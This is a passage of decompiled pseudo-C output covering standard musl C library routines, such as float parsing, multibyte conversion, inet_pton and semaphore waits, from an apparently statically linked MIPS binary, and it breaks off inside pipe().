        if (param_3 == 0) goto LAB_0005961c;
        iVar19 = *(int *)(param_1 + 0x70);
        if (iVar19 < 0) {
          return dVar24;
        }
      }
      else {
        iVar19 = *(int *)(param_1 + 0x70);
        if (iVar19 < 0) {
          return dVar24;
        }
        iVar20 = 3;
      }
LAB_00059a84:
      iVar11 = *(int *)(param_1 + 4);
      *(int *)(param_1 + 4) = iVar11 + -1;
      if (param_3 == 0) {
        return dVar24;
      }
      if (iVar20 == 3) {
        return dVar24;
      }
      if (iVar19 < 0) {
        return dVar24;
      }
      *(int *)(param_1 + 4) = iVar11 + -2;
      if (iVar20 == 4) {
        return dVar24;
      }
      *(int *)(param_1 + 4) = iVar11 + -3;
      if (iVar20 == 5) {
        return dVar24;
      }
      *(int *)(param_1 + 4) = iVar11 + -4;
      if (iVar20 == 6) {
        return dVar24;
      }
      *(int *)(param_1 + 4) = iVar11 + -5;
      return dVar24;
    }
  }
LAB_0005961c:
  if (-1 < *(int *)(param_1 + 0x70)) {
    *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
  }
LAB_0005963c:
  piVar8 = __errno_location();
  *piVar8 = 0x16;
  __shlim(param_1);
  return 0.0;
  while( true ) {
    dVar24 = dVar24 + dVar24;
    iVar11 = iVar11 - (uint)(uVar14 == 0);
    uVar10 = uVar14 - 1;
    if ((int)uVar22 < 0) break;
LAB_00059ef4:
    uVar14 = uVar10;
    uVar22 = uVar22 * 2;
    if (*(double *)(PTR_DAT_0008ffd0 + -0x2c10) <= dVar24) {
      uVar22 = uVar22 + 1;
      dVar24 = dVar24 + (dVar24 - *(double *)(puVar5 + -0x2c08));
      iVar11 = iVar11 - (uint)(uVar14 == 0);
      uVar10 = uVar14 - 1;
      if ((int)uVar22 < 0) {
        uVar14 = uVar14 + 0x1f;
        goto LAB_00059f20;
      }
      goto LAB_00059ef4;
    }
  }
  uVar14 = uVar14 + 0x1f;
LAB_00059f20:
  uVar23 = uVar14 - iVar19;
  iVar11 = (((uint)(uVar14 < uVar10) + iVar11) - (iVar19 >> 0x1f)) - (uint)(uVar14 < uVar23);
  if (((iVar11 < (int)uVar18 >> 0x1f) ||
      ((uVar23 = (uint)(uVar23 < uVar18), (int)uVar18 >> 0x1f == iVar11 && (uVar23 != 0)))) &&
     (uVar18 = (uVar10 - iVar19) + 0x20, (int)uVar18 < 0)) {
    dVar29 = scalbn(*(double *)(puVar5 + -0x2c08),uVar23);
    dVar26 = (double)iVar20;
    dVar29 = (double)copysignl(dVar29,dVar26);
  }
  else {
    if (0x34 < (int)uVar18) {
      dVar29 = 0.0;
      dVar26 = (double)iVar20;
      goto LAB_00059ffc;
    }
    dVar29 = scalbn(*(double *)(puVar5 + -0x2c08),uVar23);
    dVar26 = (double)iVar20;
    dVar29 = (double)copysignl(dVar29,dVar26);
    if (0x1f < (int)uVar18) goto LAB_00059ffc;
  }
  if ((dVar24 != 0.0) && ((uVar22 & 1) == 0)) {
    uVar22 = uVar22 + 1;
    dVar24 = 0.0;
  }
LAB_00059ffc:
  dVar25 = (double)(int)uVar22;
  if ((int)uVar22 < 0) {
    dVar25 = dVar25 + *(double *)(PTR_DAT_0008ffd0 + -0x2be8);
  }
  dVar29 = (dVar25 * dVar26 + dVar29 + dVar26 * dVar24) - dVar29;
  if (dVar29 == 0.0) {
    piVar8 = __errno_location();
    *piVar8 = 0x22;
  }
  dVar24 = (double)scalbnl(dVar29);
  return dVar24;
LAB_00059c3c:
  while (uVar10 = uVar23, bVar3 = !bVar2, bVar2 = true, iVar11 = iVar15, uVar23 = uVar10, bVar3) {
    while( true ) {
      pbVar7 = *(byte **)(param_1 + 4);
      if (pbVar7 == *(byte **)(param_1 + 0x68)) {
        uVar14 = (*(code *)puVar6)(param_1);
        goto LAB_00059c14;
      }
      *(byte **)(param_1 + 4) = pbVar7 + 1;
      uVar14 = (uint)*pbVar7;
      uVar17 = uVar14 - 0x30;
      if (9 < uVar17) goto LAB_00059c20;
LAB_00059c80:
      uVar16 = uVar10;
      iVar21 = iVar11;
      if (uVar14 == 0x2e) break;
      if (0x39 < (int)uVar14) {
        uVar17 = (uVar14 | 0x20) - 0x57;
      }
      if (iVar15 < 1) {
        if ((iVar15 == 0) && (7 < uVar23)) {
          if (0xd < uVar23) goto LAB_00059ca0;
          dVar29 = dVar29 * dVar26;
          dVar24 = dVar24 + (double)(int)uVar17 * dVar29;
        }
        else {
          uVar22 = uVar17 + uVar22 * 0x10;
        }
      }
      else {
LAB_00059ca0:
        if ((uVar17 != 0) && (!bVar4)) {
          bVar4 = true;
          dVar24 = dVar24 + dVar29 * (double)CONCAT44(uVar27,uVar28);
        }
      }
      iVar15 = (uint)(uVar23 + 1 < uVar23) + iVar15;
      bVar1 = true;
      uVar23 = uVar23 + 1;
    }
  }
  if (!bVar1) {
    if (*(int *)(param_1 + 0x70) < 0) {
LAB_0005a2b4:
      if (param_3 != 0) goto LAB_0005a134;
    }
    else {
      iVar19 = *(int *)(param_1 + 4);
      if (param_3 != 0) {
LAB_0005a228:
        *(int *)(param_1 + 4) = iVar19 + -3;
        goto LAB_0005a134;
      }
LAB_0005a118:
      *(int *)(param_1 + 4) = iVar19 + -1;
    }
    __shlim(param_1,iVar15,0,0);
    goto LAB_0005a134;
  }
  if ((iVar15 < 1) && ((iVar15 != 0 || (uVar10 < 8)))) {
    uVar13 = 0x2e;
    uVar10 = uVar10 + 1;
LAB_00059d94:
    bVar1 = uVar10 < uVar23;
    uVar14 = uVar22;
LAB_00059d98:
    uVar22 = uVar14 << 4;
    if (((uint)bVar1 + iVar15 != 0) || (uVar10 != 8)) {
      uVar22 = uVar14 << 8;
      if (((uint)(uVar23 + 2 < uVar23) + iVar15 != 0) || (uVar23 + 2 != 8)) {
        uVar22 = uVar14 << 0xc;
        if (((uint)(uVar23 + 3 < uVar23) + iVar15 != 0) || (uVar23 + 3 != 8)) {
          uVar22 = uVar14 << 0x10;
          if (((uint)(uVar23 + 4 < uVar23) + iVar15 != 0) || (uVar23 + 4 != 8)) {
            uVar22 = uVar14 << 0x14;
            if (((uint)(uVar23 + 5 < uVar23) + iVar15 != 0) || (uVar23 + 5 != 8)) {
              uVar10 = uVar23 + 6;
              iVar15 = (uint)(uVar10 < uVar23) + iVar15;
              uVar22 = uVar14 << 0x18;
              if (((iVar15 != 0) || (uVar10 != 8)) &&
                 ((uVar22 = uVar14 << 0x1c, iVar15 == 0 && (uVar10 == 6)))) {
                uVar22 = 0;
              }
            }
          }
        }
      }
    }
LAB_00059e24:
    if (uVar13 != 0x70) goto LAB_00059e2c;
    lVar30 = scanexp(param_1,param_3);
    if (lVar30 == -0x8000000000000000) {
      if (param_3 == 0) {
        __shlim(param_1);
        return 0.0;
      }
      if (*(int *)(param_1 + 0x70) < 0) {
        lVar30 = 0;
      }
      else {
        lVar30 = 0;
        *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
      }
    }
  }
  else {
LAB_00059e2c:
    if (*(int *)(param_1 + 0x70) < 0) {
      lVar30 = 0;
    }
    else {
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
      lVar30 = 0;
    }
  }
  uVar14 = uVar16 - 8;
  if (uVar22 != 0) {
    uVar10 = uVar14 * 4 + (int)lVar30;
    iVar11 = (uint)(uVar10 < uVar14 * 4) +
             (uVar14 >> 0x1e | ((uint)(uVar14 < uVar16) + iVar21 + -1) * 4) +
             (int)((ulonglong)lVar30 >> 0x20);
    iVar15 = -iVar19 >> 0x1f;
    if ((iVar15 < iVar11) || ((iVar11 == iVar15 && ((uint)-iVar19 < uVar10)))) {
      piVar8 = __errno_location();
      uVar28 = *(undefined4 *)(PTR_DAT_0008ffd0 + -0x20e4);
      uVar27 = *(undefined4 *)(PTR_DAT_0008ffd0 + -0x20e8);
    }
    else {
      iVar15 = (int)(iVar19 - 0x6aU) >> 0x1f;
      if ((iVar15 <= iVar11) && ((iVar15 != iVar11 || (iVar19 - 0x6aU <= uVar10)))) {
        uVar14 = uVar10 + 0x20;
        if ((int)uVar22 < 0) goto LAB_00059f20;
        goto LAB_00059ef4;
      }
      piVar8 = __errno_location();
      uVar28 = *(undefined4 *)(PTR_DAT_0008ffd0 + -0x20dc);
      uVar27 = *(undefined4 *)(PTR_DAT_0008ffd0 + -0x20e0);
    }
    *piVar8 = 0x22;
    return (double)iVar20 * (double)CONCAT44(uVar27,uVar28) * (double)CONCAT44(uVar27,uVar28);
  }
LAB_0005a134:
  return (double)iVar20 * 0.0;
}

// ---- realloc @ 0005a4b4 ----

void * realloc(void *__ptr,size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)__libc_realloc();
  return pvVar1;
}

// ---- copysignl @ 0005a4d0 ----

void copysignl(double param_1,double param_2)

{
  copysign(param_1,param_2);
  return;
}

// ---- fabsl @ 0005a4ec ----

void fabsl(double param_1)

{
  fabs(param_1);
  return;
}

// ---- fmodl @ 0005a508 ----

void fmodl(double param_1,double param_2)

{
  fmod(param_1,param_2);
  return;
}

// ---- frexp @ 0005a524 ----

double frexp(double __x,int *__exponent)

{
  uint uVar1;
  int *in_a2;
  
  uVar1 = (uint)((ulonglong)__x >> 0x34) & 0x7ff;
  if (uVar1 == 0) {
    if (__x == 0.0) {
      *in_a2 = 0;
    }
    else {
      __x = frexp(__x * *(double *)(PTR_DAT_0008ffd0 + -0x20a8),__exponent);
      *in_a2 = *in_a2 + -0x40;
    }
  }
  else if (uVar1 != 0x7ff) {
    *in_a2 = uVar1 - 0x3fe;
    __x = (double)((ulonglong)__x & 0x800fffffffffffff | 0x3fe0000000000000);
  }
  return __x;
}

// ---- fabs @ 0005a600 ----

double fabs(double __x)

{
  return ABS(__x);
}

// ---- scalbn @ 0005a624 ----

double scalbn(double __x,int __n)

{
  int iVar1;
  int in_a2;
  
  if (in_a2 < 0x400) {
    iVar1 = in_a2;
    if (in_a2 < -0x3fe) {
      iVar1 = in_a2 + 0x3c9;
      __x = __x * *(double *)(PTR_DAT_0008ffd0 + -0x2098);
      if (iVar1 < -0x3fe) {
        iVar1 = in_a2 + 0x792;
        __x = __x * *(double *)(PTR_DAT_0008ffd0 + -0x2098);
        if (iVar1 < -0x3fe) {
          iVar1 = -0x3fe;
        }
      }
    }
  }
  else {
    __x = __x * *(double *)(PTR_DAT_0008ffd0 + -0x20a0);
    iVar1 = in_a2 + -0x3ff;
    if (0x3ff < in_a2 + -0x3ff) {
      __x = __x * *(double *)(PTR_DAT_0008ffd0 + -0x20a0);
      iVar1 = in_a2 + -0x7fe;
      if (0x3ff < in_a2 + -0x7fe) {
        iVar1 = 0x3ff;
      }
    }
  }
  return __x * (double)((ulonglong)(uint)((iVar1 + 0x3ff) * 0x100000) << 0x20);
}

// ---- scalbnl @ 0005a6d0 ----

void scalbnl(double param_1,int param_2)

{
  scalbn(param_1,param_2);
  return;
}

// ---- mbrtowc @ 0005a6ec ----

size_t mbrtowc(wchar_t *__pwc,char *__s,size_t __n,mbstate_t *__p)

{
  uint uVar1;
  int *piVar2;
  int iVar3;
  uint uVar4;
  size_t sVar5;
  undefined4 in_HW_ULR;
  wchar_t local_10 [6];
  
  if (__p == (mbstate_t *)0x0) {
    __p = (mbstate_t *)(PTR_DAT_00090148 + -0x2e08);
  }
  uVar1 = __p->__count;
  if (__s == (char *)0x0) {
    if (uVar1 == 0) {
      return 0;
    }
  }
  else {
    if (__pwc == (wchar_t *)0x0) {
      __pwc = local_10;
    }
    if (__n == 0) {
      return 0xfffffffe;
    }
    uVar4 = (uint)(byte)*__s;
    sVar5 = __n;
    if (uVar1 == 0) {
      if (-1 < *__s) {
        *(uint *)__pwc = uVar4;
        return (uint)(uVar4 != 0);
      }
      iVar3 = getHWRegister(in_HW_ULR);
      if (**(int **)(iVar3 + -0x7018) == 0) {
        *(uint *)__pwc = (int)*__s & 0xdfff;
        return 1;
      }
      if (0x32 < uVar4 - 0xc2) goto LAB_0005a728;
      uVar1 = *(uint *)(PTR___fsmu8_000909a0 + (uVar4 - 0xc2) * 4);
      __s = __s + 1;
      sVar5 = __n - 1;
      if (__n - 1 == 0) {
LAB_0005a7ec:
        __p->__count = uVar1;
        return 0xfffffffe;
      }
    }
    if (((((int)uVar1 >> 0x1a) + (uint)((byte)*__s >> 3) | ((byte)*__s >> 3) - 0x10) & 0xfffffff8)
        == 0) {
      do {
        uVar1 = (byte)*__s - 0x80 | uVar1 << 6;
        __s = (char *)((byte *)__s + 1);
        sVar5 = sVar5 - 1;
        if (-1 < (int)uVar1) {
          *(uint *)__pwc = uVar1;
          __p->__count = 0;
          return __n - sVar5;
        }
        if (sVar5 == 0) goto LAB_0005a7ec;
      } while ((byte)*__s - 0x80 < 0x40);
    }
  }
LAB_0005a728:
  __p->__count = 0;
  piVar2 = __errno_location();
  *piVar2 = 0x58;
  return 0xffffffff;
}

// ---- mbsinit @ 0005a878 ----

int mbsinit(mbstate_t *__ps)

{
  uint uVar1;
  
  uVar1 = 1;
  if (__ps != (mbstate_t *)0x0) {
    uVar1 = (uint)(__ps->__count == 0);
  }
  return uVar1;
}

// ---- mbsrtowcs @ 0005a894 ----

size_t mbsrtowcs(wchar_t *__dst,char **__src,size_t __len,mbstate_t *__ps)

{
  byte bVar1;
  byte bVar2;
  size_t sVar3;
  int *piVar4;
  int iVar5;
  byte *pbVar6;
  byte *pbVar7;
  uint uVar8;
  uint uVar9;
  uint *__s;
  uint *puVar10;
  undefined4 in_HW_ULR;
  
  __s = (uint *)*__src;
  pbVar7 = (byte *)__len;
  if ((__ps == (mbstate_t *)0x0) || (uVar8 = __ps->__count, uVar8 == 0)) {
    iVar5 = getHWRegister(in_HW_ULR);
    if (**(int **)(iVar5 + -0x7018) != 0) {
      pbVar6 = (byte *)__len;
      puVar10 = __s;
      if (__dst == (wchar_t *)0x0) goto LAB_0005ab20;
      goto LAB_0005a9d0;
    }
    sVar3 = __len;
    if (__dst == (wchar_t *)0x0) {
      sVar3 = strlen((char *)__s);
      return sVar3;
    }
    for (; sVar3 != 0; sVar3 = sVar3 - 1) {
      bVar1 = *(byte *)__s;
      if (bVar1 == 0) {
        __dst[0] = L'\0';
        __dst[1] = L'\0';
        *__src = (char *)0x0;
        return __len - sVar3;
      }
      __s = (uint *)((int)__s + 1);
      *(uint *)__dst = (int)(char)bVar1 & 0xdfff;
      __dst = __dst + 2;
    }
  }
  else {
    if (__dst == (wchar_t *)0x0) {
      while (((((int)uVar8 >> 0x1a) + (uint)(*(byte *)__s >> 3) | (*(byte *)__s >> 3) - 0x10) &
             0xfffffff8) == 0) {
        if ((uVar8 & 0x2000000) == 0) {
          puVar10 = (uint *)((int)__s + 1);
        }
        else {
          if (0x3f < *(byte *)((int)__s + 1) - 0x80) {
LAB_0005ab70:
            __s = (uint *)((int)__s + -1);
            __dst = (wchar_t *)0x0;
            goto LAB_0005ab78;
          }
          if ((uVar8 & 0x80000) == 0) {
            puVar10 = (uint *)((int)__s + 2);
          }
          else {
            if (0x3f < *(byte *)((int)__s + 2) - 0x80) goto LAB_0005ab70;
            puVar10 = (uint *)((int)__s + 3);
          }
        }
        pbVar6 = pbVar7 + -1;
LAB_0005ab20:
        while( true ) {
          pbVar7 = pbVar6;
          __s = puVar10;
          if ((*(byte *)puVar10 - 1 < 0x7f) && (((uint)puVar10 & 3) == 0)) {
            for (; pbVar7 = (byte *)((int)puVar10 + ((int)pbVar6 - (int)__s)),
                ((*__s + 0xfefefeff | *__s) & 0x80808080) == 0; __s = __s + 1) {
            }
          }
          uVar8 = *(byte *)__s - 0xc2;
          if (0x7e < *(byte *)__s - 1) break;
          pbVar6 = pbVar7 + -1;
          puVar10 = (uint *)((int)__s + 1);
        }
        __dst = (wchar_t *)0x0;
        if (0x32 < uVar8) goto LAB_0005aad0;
        uVar8 = *(uint *)(PTR___fsmu8_000909a0 + uVar8 * 4);
        __s = (uint *)((int)__s + 1);
      }
      __dst = (wchar_t *)0x0;
    }
    else {
      __ps->__count = 0;
      while (uVar9 = (uint)(*(byte *)__s >> 3),
            ((((int)uVar8 >> 0x1a) + uVar9 | uVar9 - 0x10) & 0xfffffff8) == 0) {
        uVar8 = *(byte *)__s - 0x80 | uVar8 << 6;
        if ((int)uVar8 < 0) {
          uVar9 = *(byte *)((int)__s + 1) - 0x80;
          if (0x3f < uVar9) {
LAB_0005ac64:
            __s = (uint *)((int)__s + -1);
            goto LAB_0005ab78;
          }
          uVar8 = uVar9 | uVar8 << 6;
          if ((int)uVar8 < 0) {
            uVar9 = *(byte *)((int)__s + 2) - 0x80;
            if (0x3f < uVar9) goto LAB_0005ac64;
            __s = (uint *)((int)__s + 3);
            uVar8 = uVar9 | uVar8 << 6;
          }
          else {
            __s = (uint *)((int)__s + 2);
          }
        }
        else {
          __s = (uint *)((int)__s + 1);
        }
        *(uint *)__dst = uVar8;
        __dst = __dst + 2;
        pbVar7 = pbVar7 + -1;
LAB_0005a9d0:
        while( true ) {
          if (pbVar7 == (byte *)0x0) goto LAB_0005a98c;
          if ((*(byte *)__s - 1 < 0x7f) && (((uint)__s & 3) == 0)) {
            for (; (bVar1 = *(byte *)__s, (byte *)0x4 < pbVar7 &&
                   (((*__s + 0xfefefeff | *__s) & 0x80808080) == 0)); __s = __s + 1) {
              *(uint *)(__dst + 2) = (uint)*(byte *)((int)__s + 1);
              bVar2 = *(byte *)((int)__s + 2);
              *(uint *)__dst = (uint)bVar1;
              *(uint *)(__dst + 4) = (uint)bVar2;
              pbVar7 = pbVar7 + -4;
              *(uint *)(__dst + 6) = (uint)(byte)*__s;
              __dst = __dst + 8;
            }
          }
          uVar8 = (uint)*(byte *)__s;
          if (0x7e < uVar8 - 1) break;
          *(uint *)__dst = uVar8;
          __s = (uint *)((int)__s + 1);
          __dst = __dst + 2;
          pbVar7 = pbVar7 + -1;
        }
        if (0x32 < uVar8 - 0xc2) goto LAB_0005aad0;
        uVar8 = *(uint *)(PTR___fsmu8_000909a0 + (uVar8 - 0xc2) * 4);
        __s = (uint *)((int)__s + 1);
      }
    }
    __s = (uint *)((int)__s + -1);
    if (uVar8 == 0) {
LAB_0005aad0:
      if (*(byte *)__s == 0) {
        if (__dst != (wchar_t *)0x0) {
          __dst[0] = L'\0';
          __dst[1] = L'\0';
          *__src = (char *)0x0;
        }
        return __len - (int)pbVar7;
      }
    }
LAB_0005ab78:
    piVar4 = __errno_location();
    *piVar4 = 0x58;
    __len = 0xffffffff;
    if (__dst == (wchar_t *)0x0) {
      return 0xffffffff;
    }
  }
LAB_0005a98c:
  *__src = (char *)__s;
  return __len;
}

// ---- wcrtomb @ 0005aca4 ----

size_t wcrtomb(char *__s,wchar_t __wc,mbstate_t *__ps)

{
  byte bVar1;
  byte bVar2;
  int *piVar3;
  int iVar4;
  short in_register_00000014;
  uint uVar5;
  byte bVar6;
  undefined4 in_HW_ULR;
  
  uVar5 = CONCAT22(in_register_00000014,__wc);
  if (__s == (char *)0x0) {
    return 1;
  }
  bVar6 = (byte)__wc;
  if (uVar5 < 0x80) {
    *__s = bVar6;
    return 1;
  }
  iVar4 = getHWRegister(in_HW_ULR);
  if (**(int **)(iVar4 + -0x7018) == 0) {
    if (uVar5 - 0xdf80 < 0x80) {
      *__s = bVar6;
      return 1;
    }
  }
  else {
    bVar1 = (byte)((int)uVar5 >> 6);
    if (uVar5 < 0x800) {
      *__s = bVar1 | 0xc0;
      __s[1] = bVar6 & 0x3f | 0x80;
      return 2;
    }
    bVar2 = (byte)((int)uVar5 >> 0xc);
    if ((uVar5 < 0xd800) || (uVar5 - 0xe000 < 0x2000)) {
      *__s = bVar2 | 0xe0;
      __s[1] = bVar1 & 0x3f | 0x80;
      __s[2] = bVar6 & 0x3f | 0x80;
      return 3;
    }
    if (uVar5 - 0x10000 < 0x100000) {
      *__s = (byte)(in_register_00000014 >> 2) | 0xf0;
      __s[1] = bVar2 & 0x3f | 0x80;
      __s[2] = bVar1 & 0x3f | 0x80;
      __s[3] = bVar6 & 0x3f | 0x80;
      return 4;
    }
  }
  piVar3 = __errno_location();
  *piVar3 = 0x58;
  return 0xffffffff;
}

// ---- if_nametoindex @ 0005ae20 ----

uint if_nametoindex(char *__ifname)

{
  int iVar1;
  char acStack_30 [16];
  uint local_20;
  
  iVar1 = socket(1,0x80001,0);
  if (-1 < iVar1) {
    strncpy(acStack_30,__ifname,0x10);
    iVar1 = ioctl(iVar1,0x8933,acStack_30);
    syscall(0);
    if (-1 < iVar1) {
      return local_20;
    }
  }
  return 0;
}

// ---- inet_pton @ 0005aed4 ----

int inet_pton(int __af,char *__cp,void *__buf)

{
  char cVar1;
  bool bVar2;
  bool bVar3;
  int iVar4;
  int *piVar5;
  uint uVar6;
  undefined1 *puVar7;
  undefined1 *puVar8;
  int iVar9;
  undefined2 *puVar10;
  uint uVar11;
  uint uVar12;
  char *pcVar13;
  undefined2 uVar14;
  int iVar15;
  uint uVar16;
  undefined2 local_28 [8];
  
  if (__af == 2) {
    iVar4 = 0;
    do {
      iVar15 = 0;
      iVar9 = 0;
      do {
        pcVar13 = __cp + iVar9;
        if (9 < (int)*pcVar13 - 0x30U) {
          if (iVar9 == 0) {
            return 0;
          }
          if (iVar9 == 1) goto LAB_0005afac;
          iVar9 = 2;
          break;
        }
        iVar9 = iVar9 + 1;
        iVar15 = iVar15 * 10 + (int)*pcVar13 + -0x30;
      } while (iVar9 != 3);
      if (*__cp == '0') {
        return 0;
      }
LAB_0005afac:
      if (0xff < iVar15) {
        return 0;
      }
      *(char *)((int)__buf + iVar4) = (char)iVar15;
      if (__cp[iVar9] == '\0') {
        return (uint)(iVar4 == 3);
      }
      iVar4 = iVar4 + 1;
      if (__cp[iVar9] != '.') {
        return 0;
      }
      __cp = __cp + iVar9 + 1;
      if (iVar4 == 4) {
        return 0;
      }
    } while( true );
  }
  if (__af != 10) {
    piVar5 = __errno_location();
    *piVar5 = 0x7c;
    return -1;
  }
  if (*__cp == ':') {
    if (__cp[1] != ':') {
      return 0;
    }
    __cp = __cp + 1;
  }
  uVar6 = 0xffffffff;
  uVar16 = 0;
  while ((iVar4 = 0, *__cp == ':' && (uVar6 == 0xffffffff))) {
    local_28[uVar16 & 7] = 0;
    pcVar13 = __cp + 1;
    __cp = __cp + 1;
    uVar6 = uVar16;
    if (*pcVar13 == '\0') {
LAB_0005b244:
      bVar3 = false;
      goto LAB_0005b17c;
    }
    if (uVar16 == 7) {
      return 0;
    }
LAB_0005b0a4:
    uVar16 = uVar16 + 1;
  }
  iVar9 = 0;
  do {
    uVar14 = (undefined2)iVar4;
    uVar11 = (int)__cp[iVar9] - 0x30;
    if ((9 < uVar11) &&
       (uVar12 = (int)__cp[iVar9] | 0x20, uVar11 = uVar12 - 0x57, 5 < uVar12 - 0x61)) {
      if (iVar9 == 0) {
        return 0;
      }
      break;
    }
    iVar9 = iVar9 + 1;
    iVar4 = iVar4 * 0x10 + uVar11;
    uVar14 = (undefined2)iVar4;
  } while (iVar9 != 4);
  local_28[uVar16 & 7] = uVar14;
  cVar1 = __cp[iVar9];
  if (cVar1 == '\0') {
    if (uVar6 != 0xffffffff) goto LAB_0005b244;
    bVar3 = false;
    if (uVar16 == 7) goto LAB_0005b1e8;
  }
  else {
    if (uVar16 == 7) {
      return 0;
    }
    if (cVar1 == ':') {
      __cp = __cp + iVar9 + 1;
      goto LAB_0005b0a4;
    }
  }
  if (cVar1 != '.') {
    return 0;
  }
  if ((int)uVar16 < 6) {
    if (uVar6 == 0xffffffff) {
      return 0;
    }
  }
  else {
    bVar3 = true;
    if (uVar6 == 0xffffffff) goto LAB_0005b1e8;
  }
  uVar16 = uVar16 + 1;
  bVar3 = true;
LAB_0005b17c:
  puVar10 = local_28 + uVar6;
  memmove(local_28 + ((uVar6 + 7) - uVar16),puVar10,((uVar16 + 1) - uVar6) * 2);
  iVar4 = 0;
  while (bVar2 = iVar4 < (int)(7 - uVar16), iVar4 = iVar4 + 1, bVar2) {
    *puVar10 = 0;
    puVar10 = puVar10 + 1;
  }
LAB_0005b1e8:
  puVar10 = local_28;
  puVar7 = (undefined1 *)__buf;
  do {
    uVar14 = *puVar10;
    puVar8 = puVar7 + 2;
    *puVar7 = (char)((ushort)uVar14 >> 8);
    puVar7[1] = (char)uVar14;
    puVar10 = puVar10 + 1;
    puVar7 = puVar8;
  } while (puVar8 != (undefined1 *)((int)__buf + 0x10));
  if (bVar3) {
    iVar4 = inet_pton(2,__cp,(void *)((int)__buf + 0xc));
    return (uint)(0 < iVar4);
  }
  return 1;
}

// ---- close_file @ 0005b24c ----

void close_file(int param_1)

{
  if (param_1 != 0) {
    if (-1 < *(int *)(param_1 + 0x4c)) {
      __lockfile();
    }
    if (*(int *)(param_1 + 0x14) != *(int *)(param_1 + 0x1c)) {
      (**(code **)(param_1 + 0x24))(param_1,0,0);
    }
    if (*(int *)(param_1 + 4) != *(int *)(param_1 + 8)) {
      (**(code **)(param_1 + 0x28))(param_1);
    }
    return;
  }
  return;
}

// ---- __stdio_exit_needed @ 0005b2f4 ----

void __stdio_exit_needed(void)

{
  int *piVar1;
  int iVar2;
  
  piVar1 = (int *)__ofl_lock();
  for (iVar2 = *piVar1; iVar2 != 0; iVar2 = *(int *)(iVar2 + 0x38)) {
    close_file(iVar2);
  }
  close_file(*(undefined4 *)PTR_dummy_file_000908c8);
  close_file(*(undefined4 *)PTR_dummy_00090820);
  close_file(*(undefined4 *)PTR___stderr_used_00090824);
  return;
}

// ---- strncpy @ 0005b3a8 ----

char * strncpy(char *__dest,char *__src,size_t __n)

{
  stpncpy(__dest,__src,__n);
  return __dest;
}

// ---- a_fetch_add.isra.0 @ 0005b3e4 ----

void a_fetch_add_isra_0(int *param_1,int param_2)

{
  SYNC(0);
  *param_1 = *param_1 + param_2;
  SYNC(0);
  return;
}

// ---- cleanup @ 0005b40c ----

void cleanup(EVP_PKEY_CTX *ctx)

{
  a_fetch_add_isra_0(ctx,0xffffffff);
  return;
}

// ---- __sem_timedwait_time64 @ 0005b42c ----

undefined4 __sem_timedwait_time64(sem_t *param_1,undefined4 param_2)

{
  int iVar1;
  undefined4 uVar2;
  int *piVar3;
  int iVar4;
  undefined *puVar5;
  undefined1 auStack_30 [16];
  
  pthread_testcancel();
  iVar1 = sem_trywait(param_1);
  iVar4 = 0x65;
  if (iVar1 == 0) {
LAB_0005b494:
    uVar2 = 0;
  }
  else {
    while (((iVar4 = iVar4 + -1, iVar4 != 0 && (param_1->__align < 1)) &&
           (*(int *)(param_1->__size + 4) == 0))) {
      SYNC(0);
    }
    puVar5 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x4bf4;
    do {
      iVar1 = sem_trywait(param_1);
      if (iVar1 == 0) goto LAB_0005b494;
      a_fetch_add_isra_0(param_1->__size + 4,1);
      SYNC(0);
      if (param_1->__align == 0) {
        param_1->__align = -1;
      }
      SYNC(0);
      _pthread_cleanup_push(auStack_30,puVar5,param_1->__size + 4);
      iVar1 = __timedwait_cp(param_1,0xffffffff,0,param_2,*(undefined4 *)(param_1->__size + 8));
      _pthread_cleanup_pop(auStack_30,1);
    } while (iVar1 == 0);
    piVar3 = __errno_location();
    *piVar3 = iVar1;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- sem_trywait @ 0005b5d4 ----

int sem_trywait(sem_t *__sem)

{
  int iVar1;
  int *piVar2;
  uint uVar3;
  int iVar4;
  
  do {
    iVar1 = __sem->__align;
    if (iVar1 < 1) {
      piVar2 = __errno_location();
      *piVar2 = 0xb;
      return -1;
    }
    uVar3 = 0;
    if (iVar1 == 1) {
      uVar3 = (uint)(*(int *)(__sem->__size + 4) != 0);
    }
    SYNC(0);
    iVar4 = __sem->__align;
    if (iVar1 == iVar4) {
      __sem->__align = (iVar1 + -1) - uVar3;
    }
    SYNC(0);
  } while (iVar1 != iVar4);
  return 0;
}

// ---- __clock_nanosleep_time64 @ 0005b670 ----

int __clock_nanosleep_time64(uint *param_1,uint *param_2,uint *param_3,int *param_4)

{
  int iVar1;
  undefined4 uVar2;
  uint *puVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint *puVar8;
  uint local_38;
  uint local_34;
  int local_30;
  uint local_2c;
  
  if (param_1 == (uint *)0x3) {
    return 0x16;
  }
  uVar6 = param_3[1];
  uVar5 = *param_3;
  uVar7 = param_3[3];
  puVar8 = &local_38;
  uVar4 = uVar6;
  if ((uVar6 + 0x80000000 < uVar6) + uVar5 != 0) {
    local_30 = (int)uVar7 >> 0x1f;
    local_38 = uVar5;
    local_34 = uVar6;
    local_2c = uVar7;
    iVar1 = __syscall_cp(0x1137,param_1,param_2,puVar8,param_4,0,0);
    if (iVar1 != -0x59) goto LAB_0005b734;
    uVar4 = 0x7fffffff - ((int)uVar5 >> 0x1f);
  }
  if (param_1 == (uint *)0x0 && param_2 == (uint *)0x0) {
    uVar2 = 0x1046;
    param_1 = puVar8;
    puVar3 = puVar8;
    puVar8 = (uint *)0x0;
  }
  else {
    uVar2 = 0x10a9;
    puVar3 = param_2;
  }
  local_38 = uVar4;
  local_34 = uVar7;
  iVar1 = __syscall_cp(uVar2,param_1,puVar3,puVar8,puVar8,0,0);
  if (((iVar1 == -4) && (param_4 != (int *)0x0)) && (((uint)param_2 & 1) == 0)) {
    uVar7 = local_38 + (uVar6 - uVar4);
    *param_4 = (uint)(uVar7 < local_38) +
               ((int)local_38 >> 0x1f) +
               ((uVar5 - ((int)uVar4 >> 0x1f)) - (uint)(uVar6 < uVar6 - uVar4));
    param_4[1] = uVar7;
    param_4[3] = local_34;
  }
LAB_0005b734:
  return -iVar1;
}

// ---- pipe @ 0005b830 ----

int pipe(int *__pipedes)

{
  int iVar1;
  int in_v1;
  int in_a3;
  
  syscall(0);
  if (in_a3 != 0) {
